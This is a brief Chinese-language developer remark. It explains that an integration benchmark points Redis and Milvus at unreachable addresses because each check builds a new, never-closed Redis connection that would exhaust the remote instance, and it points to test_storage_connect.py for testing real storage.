> 顺带一提，这也是为什么集成 benchmark 把 Redis/Milvus 指到不可达地址：每次检查都 `build_everything` 一次，每次新建一个 Redis 连接且从不关闭，跑二十来条就把远程实例的连接数打满，后面全阻塞。想测真实存储，用 `test_storage_connect.py`。



